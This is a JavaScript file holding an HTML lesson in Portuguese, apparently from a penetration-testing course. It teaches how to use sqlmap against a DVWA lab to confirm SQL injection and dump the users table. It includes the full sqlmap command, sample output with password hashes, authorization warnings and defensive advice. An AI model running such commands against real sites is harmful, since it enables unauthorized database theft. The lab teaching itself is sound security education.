// Aula: sqlmap com autorizacao. Edite o HTML dentro das crases.
AVANCADO.textos.websqlmap = String.raw`
<p class="meta"><span><b>Objetivo:</b> usar o sqlmap para confirmar e explorar uma injeção de SQL, com responsabilidade.</span><span><b>Pré-requisito:</b> <a href="#avancado-webdvwa">Injeção de SQL na mão</a>.</span><span><b>Tempo:</b> cerca de 30 min.</span></p>

<p>Depois de entender a injeção na mão, você conhece a ferramenta que a automatiza: o <code>sqlmap</code>. Ele testa dezenas de variações, descobre o tipo de injeção e extrai dados sozinho. Justamente por ser poderoso, pede cuidado redobrado com a autorização.</p>

<div class="aviso"><p><b>O sqlmap é intrusivo de verdade.</b> Ele injeta muitas consultas e pode alterar ou apagar dados. Só o aponte para o seu laboratório ou para um alvo cujo escopo escrito permita teste de injeção. Nunca contra um site de terceiro.</p></div>

<h2>Apontar para o parâmetro certo</h2>
<p>O alvo é o mesmo endereço do DVWA, com o parâmetro <code>id</code>. Como a página exige login, passamos o cookie da sessão. O <code>--batch</code> aceita as respostas padrão sem perguntar:</p>
<pre class="cmd"><span class="p">kali@kali:~$</span> <b>sqlmap</b> -u 'http://192.168.56.30/vulnerabilities/sqli/?id=1&amp;Submit=Submit' \
  --cookie='PHPSESSID=...;security=low' -p id --batch --dump -T users -D dvwa</pre>
<dl class="params">
<dt>-u</dt><dd>O endereço com o parâmetro a testar.</dd>
<dt>--cookie</dt><dd>O cookie da sessão, para o sqlmap entrar autenticado.</dd>
<dt>-p id</dt><dd>O parâmetro a injetar. Sem isto, ele testa todos.</dd>
<dt>--dump -T users -D dvwa</dt><dd>Extrair a tabela <code>users</code> do banco <code>dvwa</code>.</dd>
<dt>--batch</dt><dd>Não perguntar nada; usar as respostas padrão.</dd>
</dl>

<h2>O que ele descobre</h2>
<p>O sqlmap primeiro confirma a injeção e diz de quantos tipos ela é:</p>
<pre class="saida">the back-end DBMS is MySQL
Type: boolean-based blind
Type: error-based
Type: time-based blind
Type: UNION query  -  2 columns</pre>
<p>Depois, extrai a tabela, do jeito que você fez na mão, só que pronta:</p>
<pre class="saida">Database: dvwa
Table: users  [5 entries]
+---------+---------+----------------------------------+------------+
| user_id | user    | password                         | first_name |
+---------+---------+----------------------------------+------------+
| 1       | admin   | 5f4dcc3b5aa765d61d8327deb882cf99 | admin      |
| 2       | gordonb | e99a18c428cb38d5f260853678922e03 | Gordon     |
| 4       | pablo   | 0d107d09f5bbe40cade3de5c71e9e9b7 | Pablo      |
+---------+---------+----------------------------------+------------+</pre>
<p>Repare: ele chegou ao mesmo resultado da aula anterior. A diferença é que, numa injeção difícil (do tipo "cega", sem resposta visível), o sqlmap faz o trabalho pesado que à mão levaria horas.</p>

<h2>Usar com juízo</h2>
<ul>
<li>Entenda a falha <b>antes</b> de automatizar. O sqlmap sem entendimento gera relatórios que você não sabe explicar.</li>
<li>Evite <code>--dump-all</code> e opções que escrevem no banco em alvo real. Extraia só o que o escopo pede, muitas vezes uma prova pequena basta.</li>
<li>Ele é barulhento: a defesa vê uma enxurrada de consultas estranhas. Em um teste combinado, avise.</li>
</ul>

<h2>O outro lado</h2>
<p>A defesa contra o sqlmap é exatamente a da aula anterior: consulta parametrizada elimina a injeção na raiz, e aí nenhuma ferramenta a encontra. Um firewall de aplicação (WAF) ajuda a detectar e barrar as tentativas, mas é remendo: corrija o código. Monitorar picos de erros de SQL no servidor costuma ser o primeiro sinal de um sqlmap rodando.</p>

<details class="resp"><summary>Exercício: o sqlmap diz "time-based blind". O que é uma injeção "cega"?</summary><div class="corpo">
<p>É uma injeção em que a página não mostra o resultado da consulta, nem mensagens de erro. O atacante não vê os dados diretamente, então pergunta por "sim ou não": por exemplo, "se a primeira letra da senha for 'a', espere 5 segundos". Medindo se a resposta demorou, ele deduz a letra, e repete, caractere por caractere. É lento e inviável à mão para muitos dados, e é exatamente onde o sqlmap brilha. Que a falha seja cega não a torna menos grave: os dados saem do mesmo jeito, só mais devagar.</p>
</div></details>

<p class="fim">Fonte: <a href="https://github.com/sqlmapproject/sqlmap/wiki" rel="noopener noreferrer">Manual do sqlmap</a>. Próxima aula: <a href="#avancado-webjuice">Juice Shop e o OWASP Top 10</a>.</p>
`;
